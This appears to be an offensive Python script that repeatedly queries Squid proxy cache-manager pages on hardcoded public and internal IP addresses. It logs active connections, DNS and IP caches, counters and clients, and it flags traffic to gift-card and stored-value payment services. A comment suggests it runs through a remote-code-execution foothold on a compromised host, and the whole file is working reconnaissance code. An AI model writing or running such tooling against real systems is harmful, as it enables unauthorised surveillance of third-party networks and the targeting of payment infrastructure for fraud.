import socket, time, json, re, sys, os, hashlib

RG = ['52.49.32.208', '63.32.253.39', '52.211.245.58']
TP = ['10.31.169.148', '10.31.221.97', '10.31.242.36']
DUR = int(sys.argv[1]) if len(sys.argv) > 1 else 2700
IV = float(sys.argv[2]) if len(sys.argv) > 2 else 0.5
OUTDIR = '/tmp/i30040'
os.makedirs(OUTDIR, exist_ok=True)
F_ACT = OUTDIR + '/act.jsonl'
F_FQ = OUTDIR + '/fq_digest.jsonl'
F_CT = OUTDIR + '/counters.jsonl'
F_CTR = OUTDIR + '/clients.jsonl'
F_KW = OUTDIR + '/kw.txt'
F_SUM = OUTDIR + '/summary.txt'
F_EXC = OUTDIR + '/excerpt.txt'
KW = ['storedvalue', 'wbiprod', 'signon', 'dxcrg', 'dxrwg', 'currys', 'smartpay', 'xoxoday',
      'tangocard', 'rewardlink', 'youronlinevouchers', '65.82.130', 'svs', 'giftcard', 'firstdata', 'e-comm']
SELF_LOCAL = set(RG + TP)


def mgr(ipp, what, timeout=4, maxread=500000):
    try:
        s = socket.create_connection((ipp, 80), timeout=3)
        s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % what).encode())
        d = b''
        while True:
            x = s.recv(65536)
            if not x:
                break
            d += x
            if len(d) > maxread:
                break
        s.close()
        body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else d
        return body
    except Exception:
        return None


def parse_active(body):
    txt = body.decode('utf8', 'replace')
    out = []
    for m in re.finditer(r'Connection: (0x[0-9a-f]+)(.*?)(?=\nConnection: |\Z)', txt, re.S):
        blk = m.group(2)
        def g(pat):
            mm = re.search(pat, blk)
            return mm.group(1) if mm else ''
        remote = g(r'remote: (\S+)'); local = g(r'local: (\S+)')
        uri = g(r'\nuri (\S+)'); lt = g(r'logType (\S+)')
        if not remote:
            continue
        rip = remote.split(':')[0]
        if rip in SELF_LOCAL and ('cache_object' in uri or local.endswith(':80')):
            continue
        out.append([remote, local, uri, lt])
    return out


def fq_parselines(body):
    d = {}; kw = []
    for l in body.decode('utf8', 'replace').split('\n'):
        s = l.strip()
        if not s:
            continue
        low = s.lower()
        if any(k in low for k in KW):
            kw.append(s[:220])
        parts = s.split()
        if len(parts) >= 4 and re.match(r'^-?\d+$', parts[1]):
            d[parts[-1]] = (parts[0], parts[1], parts[2])
    return d, kw


t0 = time.time(); end = t0 + DUR
f_act = open(F_ACT, 'w'); f_fq = open(F_FQ, 'w'); f_ct = open(F_CT, 'w'); f_ctr = open(F_CTR, 'w')
f_kw = open(F_KW, 'w')
f_kw.write('poll_start epoch=%d dur=%d iv=%s\n' % (int(t0), DUR, IV)); f_kw.flush()

prev_fq = {'rg': {}, 'tp': {}}
fq_seen_hash = {'rg': '', 'tp': ''}
first_fq = {'rg': {}, 'tp': {}}
novel = {}
stored_hits = []
npoll = 0; errs = 0; kw_hits = 0
last_fq = 0; last_ip = 0; last_ct = 0; last_ctr = 0
clients_seen = {'rg': set(), 'tp': set()}
ct_first = {}; ct_last = {}
fq_stored_last = {'rg': [], 'tp': []}


def write_summary(done=False):
    el = time.time() - t0
    L = []
    L.append('POLL_%s start=%d now=%d dur=%.0f polls=%d errs=%d kw_hits=%d stored_hits=%d' % (
        'DONE' if done else 'RUN', int(t0), int(time.time()), el, npoll, errs, kw_hits, len(stored_hits)))
    L.append('STORED_HITS:')
    for h in stored_hits[-40:]:
        L.append('  ' + h[:300])
    for side in ('rg', 'tp'):
        L.append('FQ_STORED_%s (%d): %s' % (side.upper(), len(fq_stored_last[side]), json.dumps(fq_stored_last[side][-30:])[:1500]))
    L.append('NOVEL_DESTS count=%d' % len(novel))
    for (rem, loc), v in sorted(novel.items(), key=lambda x: -x[1][0])[:80]:
        L.append('DEST %s -> %s n=%d first=%d last=%d uri=%s lt=%s' % (rem, loc, v[0], int(v[1]), int(v[2]), v[3], v[4]))
    L.append('CLIENTS rg=%s' % sorted(clients_seen['rg'])[:60])
    L.append('CLIENTS tp=%s' % sorted(clients_seen['tp'])[:60])
    L.append('CTR_FIRST %s' % json.dumps(ct_first, separators=(',', ':'))[:400])
    L.append('CTR_LAST  %s' % json.dumps(ct_last, separators=(',', ':'))[:400])
    txt = '\n'.join(L)
    open(F_SUM, 'w').write(txt)
    # short excerpt (must be small for RCE bar read)
    E = []
    E.append('POLL_%s start=%d now=%d dur=%.0f polls=%d errs=%d kw=%d stored=%d nov=%d' % (
        'DONE' if done else 'RUN', int(t0), int(time.time()), el, npoll, errs, kw_hits, len(stored_hits), len(novel)))
    for h in stored_hits[-12:]:
        E.append('SH|' + h[:260])
    for side in ('rg', 'tp'):
        E.append('FQS_%s|%s' % (side, json.dumps(fq_stored_last[side][-8:])[:500]))
    top = sorted(novel.items(), key=lambda x: -x[1][0])[:18]
    for (rem, loc), v in top:
        E.append('D %s->%s n=%d %s %s' % (rem, loc, v[0], v[3], v[4]))
    E.append('CTR %s -> %s' % (json.dumps(ct_first, separators=(',', ':'))[:150], json.dumps(ct_last, separators=(',', ':'))[:150]))
    open(F_EXC, 'w').write('\n'.join(E)[:4000])


def handle_kw(now, side, page, body_txt):
    global kw_hits
    low = body_txt.lower()
    hits = [k for k in KW if k in low]
    if hits:
        kw_hits += 1
        f_kw.write('=== t=%d side=%s page=%s hits=%s\n' % (int(now), side, page, ','.join(hits)))
        # save lines around hits (max 4000 chars)
        lines = body_txt.split('\n')
        keep = []
        for i, l in enumerate(lines):
            if any(k in l.lower() for k in KW):
                keep.append(l[:240])
        f_kw.write('\n'.join(keep[:60]) + '\n'); f_kw.flush()
        if any(k in low for k in ('storedvalue', '65.82.130', 'wbiprod', 'signon', 'svs')):
            stored_hits.append('t=%d %s/%s %s' % (int(now), side, page, '; '.join(keep[:6])[:260]))
            f_kw.write('>>> STORED HIT at t=%d side=%s page=%s\n' % (int(now), side, page)); f_kw.flush()


while time.time() < end:
    now = time.time()
    # active_requests: rg every tick, tp every 4th tick
    body = mgr(RG[0], 'active_requests', timeout=4)
    if body is not None:
        conns = parse_active(body)
        f_act.write(json.dumps({'t': round(now, 2), 'side': 'rg', 'n': len(conns), 'c': conns}, separators=(',', ':')) + '\n')
        handle_kw(now, 'rg', 'active_requests', body.decode('utf8', 'replace'))
        for c in conns:
            rem = c[0].split(':')[0]
            k = (rem, c[1])
            if k not in novel:
                novel[k] = [0, now, now, c[2], c[3]]
            novel[k][0] += 1; novel[k][2] = now
    else:
        errs += 1
    if npoll % 4 == 0:
        body = mgr(TP[0], 'active_requests', timeout=4)
        if body is not None:
            conns = parse_active(body)
            f_act.write(json.dumps({'t': round(now, 2), 'side': 'tp', 'n': len(conns), 'c': conns}, separators=(',', ':')) + '\n')
            handle_kw(now, 'tp', 'active_requests', body.decode('utf8', 'replace'))
            for c in conns:
                rem = c[0].split(':')[0]
                k = (rem, c[1])
                if k not in novel:
                    novel[k] = [0, now, now, c[2], c[3]]
                novel[k][0] += 1; novel[k][2] = now
        else:
            errs += 1
    f_act.flush()
    npoll += 1

    if now - last_fq >= 3:
        for side, pool in (('rg', RG), ('tp', TP)):
            body = mgr(pool[0], 'fqdncache', timeout=8)
            if body is None:
                continue
            d, kw = fq_parselines(body)
            h = hashlib.md5(body).hexdigest()
            if not first_fq[side]:
                first_fq[side] = d
            resets = []; newnames = []
            for name, v in d.items():
                if name in prev_fq[side]:
                    old = prev_fq[side][name][1]
                    try:
                        if abs(int(v[1])) + 30 < abs(int(old)):
                            resets.append([name, old, v[1]])
                    except Exception:
                        pass
                elif name not in first_fq[side]:
                    newnames.append([name, v[1]])
            if h != fq_seen_hash[side]:
                fq_seen_hash[side] = h
                rec = {'t': round(now, 2), 'side': side, 'hash': h, 'n': len(d),
                       'resets': resets[:50], 'newnames': newnames[:80], 'kw': kw[:60]}
                f_fq.write(json.dumps(rec, separators=(',', ':')) + '\n'); f_fq.flush()
                if resets or newnames:
                    print('FQ_CHANGE', side, 'resets', resets[:10], 'new', newnames[:10], flush=True)
                if kw:
                    kw_hits += 1
                    f_kw.write('=== t=%d side=%s FQ kw=%d\n' % (int(now), side, len(kw)))
                    for l in kw[:80]:
                        f_kw.write(l + '\n')
                    f_kw.flush()
                    if any(('storedvalue' in l.lower() or '65.82.130' in l) for l in kw):
                        stored_hits.append('t=%d %s/FQ %s' % (int(now), side, '; '.join(kw[:5])[:260]))
                        f_kw.write('>>> STORED HIT at t=%d side=%s page=fqdncache\n' % (int(now), side)); f_kw.flush()
            fq_stored_last[side] = [l for l in d.items() if 'storedvalue' in l[0].lower() or l[0].startswith('65.82.130')][:40] if False else [[k, v[0], v[1]] for k, v in d.items() if ('storedvalue' in k.lower() or k.startswith('65.82.130'))][:40]
            prev_fq[side] = d
        last_fq = now

    if now - last_ip >= 8:
        for side, pool in (('rg', RG), ('tp', TP)):
            body = mgr(pool[0], 'ipcache', timeout=8)
            if body is not None:
                txt = body.decode('utf8', 'replace')
                n_st = sum(1 for l in txt.split('\n') if 'storedvalue' in l.lower() or '65.82.130' in l)
                if n_st:
                    lines = [l.strip() for l in txt.split('\n') if 'storedvalue' in l.lower() or '65.82.130' in l]
                    f_kw.write('=== t=%d side=%s IPCACHE stored_lines=%d\n' % (int(now), side, n_st))
                    f_kw.write('\n'.join(lines[:40]) + '\n'); f_kw.flush()
                    stored_hits.append('t=%d %s/IPCACHE %s' % (int(now), side, '; '.join(lines[:4])[:240]))
                handle_kw(now, side, 'ipcache', txt)
        last_ip = now

    if now - last_ct >= 10:
        for side, pool in (('rg', RG), ('tp', TP)):
            body = mgr(pool[0], 'counters', timeout=6)
            if body is None:
                continue
            d = {}
            for l in body.decode('utf8', 'replace').split('\n'):
                if '=' in l:
                    k, v = l.split('=', 1)
                    d[k.strip()] = v.strip()
            rec = {'t': round(now, 2), 'side': side,
                   'client_http.requests': d.get('client_http.requests'),
                   'client_http.hits': d.get('client_http.hits'),
                   'client_http.errors': d.get('client_http.errors'),
                   'server.all.requests': d.get('server.all.requests'),
                   'server.http.requests': d.get('server.http.requests'),
                   'server.other.requests': d.get('server.other.requests')}
            f_ct.write(json.dumps(rec, separators=(',', ':')) + '\n'); f_ct.flush()
            if side not in ct_first:
                ct_first[side] = rec
            ct_last[side] = rec
        last_ct = now

    if now - last_ctr >= 12:
        for side, pool in (('rg', RG), ('tp', TP)):
            body = mgr(pool[0], 'client_list', timeout=6)
            if body is None:
                continue
            txt = body.decode('utf8', 'replace')
            cl = [[m.group(1), int(m.group(2))] for m in re.finditer(r'Address: (\S+)\nCurrently established connections: (\d+)', txt)]
            for a, _ in cl:
                clients_seen[side].add(a)
            f_ctr.write(json.dumps({'t': round(now, 2), 'side': side, 'cl': cl}, separators=(',', ':')) + '\n'); f_ctr.flush()
        last_ctr = now

    if npoll % 60 == 0:
        write_summary()
        if npoll % 600 == 0:
            print('STATE', 't=%d polls=%d errs=%d kw=%d stored=%d nov=%d' % (int(time.time()), npoll, errs, kw_hits, len(stored_hits), len(novel)), flush=True)

    dt = IV - (time.time() - now)
    if dt > 0:
        time.sleep(dt)

f_act.close(); f_fq.close(); f_ct.close(); f_ctr.close(); f_kw.close()
write_summary(done=True)
print('POLL_DONE polls=%d errs=%d kw=%d stored=%d nov=%d' % (npoll, errs, kw_hits, len(stored_hits), len(novel)))
print(open(F_EXC).read()[:3500])
